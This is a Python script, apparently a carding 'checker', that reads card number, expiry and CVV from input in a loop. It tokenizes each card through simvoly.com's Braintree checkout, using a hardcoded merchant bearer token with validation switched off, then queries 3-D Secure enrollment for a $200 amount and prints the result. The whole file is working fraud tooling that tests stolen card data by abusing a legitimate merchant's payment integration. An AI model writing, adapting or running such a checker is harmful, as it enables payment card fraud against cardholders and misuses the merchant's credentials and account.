import arequest, asyncio
async def main(cc,mm,yy,cvv):
    async with arequest.Session() as r:
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
        }

        response = await r.get('https://simvoly.com/200-weekly-2', headers=headers)
        headers = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9,bn;q=0.8',
            'authorization': 'Bearer eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3Njc5NTMyOTEsImp0aSI6IjFlZjM5Mjg5LWFmMTItNGU4ZS05MWNlLTIyYWQzMjRhNDY1ZCIsInN1YiI6InFoaGJjemprZ200OHh4cmsiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6InFoaGJjemprZ200OHh4cmsiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbIm1hbmFnZV92YXVsdCJdLCJzY29wZSI6WyJCcmFpbnRyZWU6VmF1bHQiLCJCcmFpbnRyZWU6Q2xpZW50U0RLIl0sIm9wdGlvbnMiOnsibWVyY2hhbnRfYWNjb3VudF9pZCI6InNpbXZvbHlVU0QiLCJwYXlwYWxfY2xpZW50X2lkIjoiQVg0ajE5Y3JxLS1BbUY0SDFSQXVKZEVvcW9GbEhRN0xlT2s5ZWp4TWVwbTBrUUJzaGhobHdxeVNIUWZnX0dpOXFpR2x2S1dnUzlSbFdJUEQifX0.AgCHwvd0Z-oWA6wa0Kp5swOE80u9uEWWpzkOpLGSa6v8SFiWtnFbBuGOEVdCmX_DJilT-dmgR5qDx-4kv0z1rQ',
            'braintree-version': '2018-05-10',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://assets.braintreegateway.com/',
            'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
        }

        json_data = {
            'clientSdkMetadata': {
                'source': 'client',
                'integration': 'dropin2',
                'sessionId': '5f197c38-edfe-4c47-971d-a78cd3bf2021',
            },
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId       }     }   } }',
            'variables': {
                'input': {
                    'creditCard': {
                        'number': cc,
                        'expirationMonth': mm,
                        'expirationYear': yy,
                        'cvv': cvv,
                    },
                    'options': {
                        'validate': False,
                    },
                },
            },
            'operationName': 'TokenizeCreditCard',
        }

        response = await r.post('https://payments.braintree-api.com/graphql', headers=headers, json=json_data)
        token = response.json().get('data', {}).get('tokenizeCreditCard', {}).get('token')
        print(token)
        headers = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9,bn;q=0.8',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://simvoly.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://simvoly.com/',
            'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
        }

        json_data = {
            'amount': '200.00',
            'additionalInfo': {
                'acsWindowSize': '03',
            },
            'bin': '547415',
            'dfReferenceId': '0_824de9c9-e41f-4bb3-b596-656894e62b7c',
            'clientMetadata': {
                'requestedThreeDSecureVersion': '2',
                'sdkVersion': 'web/3.115.1',
                'cardinalDeviceDataCollectionTimeElapsed': 478,
                'issuerDeviceDataCollectionTimeElapsed': 10974,
                'issuerDeviceDataCollectionResult': True,
            },
            'authorizationFingerprint': 'eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3Njc5NTMyOTEsImp0aSI6IjFlZjM5Mjg5LWFmMTItNGU4ZS05MWNlLTIyYWQzMjRhNDY1ZCIsInN1YiI6InFoaGJjemprZ200OHh4cmsiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6InFoaGJjemprZ200OHh4cmsiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbIm1hbmFnZV92YXVsdCJdLCJzY29wZSI6WyJCcmFpbnRyZWU6VmF1bHQiLCJCcmFpbnRyZWU6Q2xpZW50U0RLIl0sIm9wdGlvbnMiOnsibWVyY2hhbnRfYWNjb3VudF9pZCI6InNpbXZvbHlVU0QiLCJwYXlwYWxfY2xpZW50X2lkIjoiQVg0ajE5Y3JxLS1BbUY0SDFSQXVKZEVvcW9GbEhRN0xlT2s5ZWp4TWVwbTBrUUJzaGhobHdxeVNIUWZnX0dpOXFpR2x2S1dnUzlSbFdJUEQifX0.AgCHwvd0Z-oWA6wa0Kp5swOE80u9uEWWpzkOpLGSa6v8SFiWtnFbBuGOEVdCmX_DJilT-dmgR5qDx-4kv0z1rQ',
            'braintreeLibraryVersion': 'braintree/web/3.115.1',
            '_meta': {
                'merchantAppId': 'simvoly.com',
                'platform': 'web',
                'sdkVersion': '3.115.1',
                'source': 'client',
                'integration': 'custom',
                'integrationType': 'custom',
                'sessionId': '5f197c38-edfe-4c47-971d-a78cd3bf2021',
            },
        }

        response = await r.post(
            f'https://api.braintreegateway.com/merchants/qhhbczjkgm48xxrk/client_api/v1/payment_methods/{token}/three_d_secure/lookup',
            headers=headers,
            json=json_data,
        )
        status = response.json()['paymentMethod']['threeDSecureInfo']['status']
        enrolled = response.json()['paymentMethod']['threeDSecureInfo']['enrolled']
        print(f'Status: {status}, Enrolled: {enrolled}')
        
if __name__ == '__main__':
    while True:
        card = input("Enter card details (cc|mm|yy|cvv): ")
        cc, mm, yy, cvv = card.split('|')
        if len(yy) == 2:
            yy = '20' + yy
        asyncio.run(main(cc, mm, yy, cvv))
        